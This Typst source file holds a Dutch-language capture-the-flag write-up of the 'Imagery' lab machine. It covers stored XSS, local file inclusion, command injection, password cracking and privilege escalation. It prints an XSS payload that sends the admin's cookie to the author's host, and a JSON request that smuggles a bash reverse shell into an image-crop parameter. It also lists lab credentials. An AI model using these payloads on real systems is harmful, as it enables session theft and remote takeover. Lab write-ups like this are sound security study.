#import "/template.typ": article

#document(
  "/writeups/imagery.html",
  title: "Imagery",
  date: datetime(year: 2025, month: 10, day: 11),
  keywords: ("linux", "medium"),
)[
  #show: article

  Na het aanmaken van een account is het mogelijk om images te uploaden. Om niet
  gelijk te focussen op file-upload-exploits eerst verder gaan kijken of er nog
  andere mogelijke interessante onderdelen zijn. Zo is er een admin panel waar
  ik natuurlijk niet bij mag maar bij het lopen door alle `fetch()` calls in de
  JavaScript kwam ik de bug reports code tegen.

  Dit is iets wat gereviewed kan worden door een admin en in de code kan ik zien
  dat dit als ruwe HTML gerenderd wordt voor de admin. Hier zit dus een XSS in
  waarmee ik mogelijk een admin token kan krijgen.

  Een andere observatie is een `download log` functie maar die kan alleen door
  admins aangeroepen worden, is dit een LFI?

  = Payload XSS

  Hiervoor maak ik een bug-report aan met daarin de volgende _description_:

  ```javascript
  <img
    src="x"
    onerror="fetch('http://10.10.16.26:8000/q/' + btoa(document.cookie))"
  />
  ```

  Cool, hiermee krijg ik een admin cookie!

  = LFI

  Mijn download log aanname was correct, hiermee hebben we een LFI te pakken

  ```
  root:x:0:0:root:/root:/bin/bash
  mark:x:1002:1002::/home/mark:/bin/bash
  ```

  = Command injection

  Na een hele stapel code bestanden te hebben gedownload, inclusief een
  `db.json` bestand met wachtwoorden, lijkt het er op dat er een command
  injection zit in het aanpassen/converten van een image. Dit is alleen
  toegankelijk voor de test user maar daar heb ik het wachtwoord van (_via
  db.json_)

  ```
  testuser@imagery.htb:iambatman
  ```

  Via het volgende request krijg ik een revshell:

  ```http
  POST /apply_visual_transform HTTP/1.1
  Host: 10.10.11.88:8000
  Content-Type: application/json
  Content-Length: 190
  Cookie: session=.eJxNjTEOgzAMRe_iuWKjRZno2FNELjGJJWJQ7AwIcfeSAanjf_9J74DAui24fwI4oH5-xlca4AGs75BZwM24KLXtOW9UdBU0luiN1KpS-Tdu5nGa1ioGzkq9rsYEM12JWxk5Y6Syd8m-cP4Ay4kxcQ.aOppNg.-YV0i-y9RF6EnI5n4heGF63am-0

  {
  	"imageId":"1914a7e2-36ef-403e-9359-dcf38ec0dc8c",
  	"transformType":"crop",
  	"params":{
  		"x":1,
  		"y":"0 /dev/null; bash -c '/bin/sh -i >& /dev/tcp/10.10.16.26/9001 0>&1'; #",
  		"width":39,
  		"height":49
  	}
  }
  ```

  In de code voor de bot-user die draait voor de XSS kom ik ook de credentials
  voor de admin user tegen:

  ```
  admin@imagery.htb:strongsandofbeach
  ```

  = Foothold

  In `/var/backup` is een backup te vinden die met AES encrypted is. Met een
  script en de rockyou database vind ik uiteindelijk het wachtwoord. Namelijk
  `bestfriends`. In de backup in dezelfde `db.json` staat ook de mark user.

  Kleine hashcat later en ik heb een extra account

  ```
  mark:supersmash
  ```

  Deze credentials werken ook met SSH!

  = PrivEsc

  Als mark en de simpele `sudo -l` check is te zien dat Mark
  `/usr/local/bin/charcol` als root mag uitvoeren. In deze tool zit de
  mogelijkheid om cronjobs toe te voegen waarmee dus ook eigen commands onder
  root gedraaid kunnen worden. Een kleine moeite om hier iets te maken dat de
  root flag opstuurt.
]
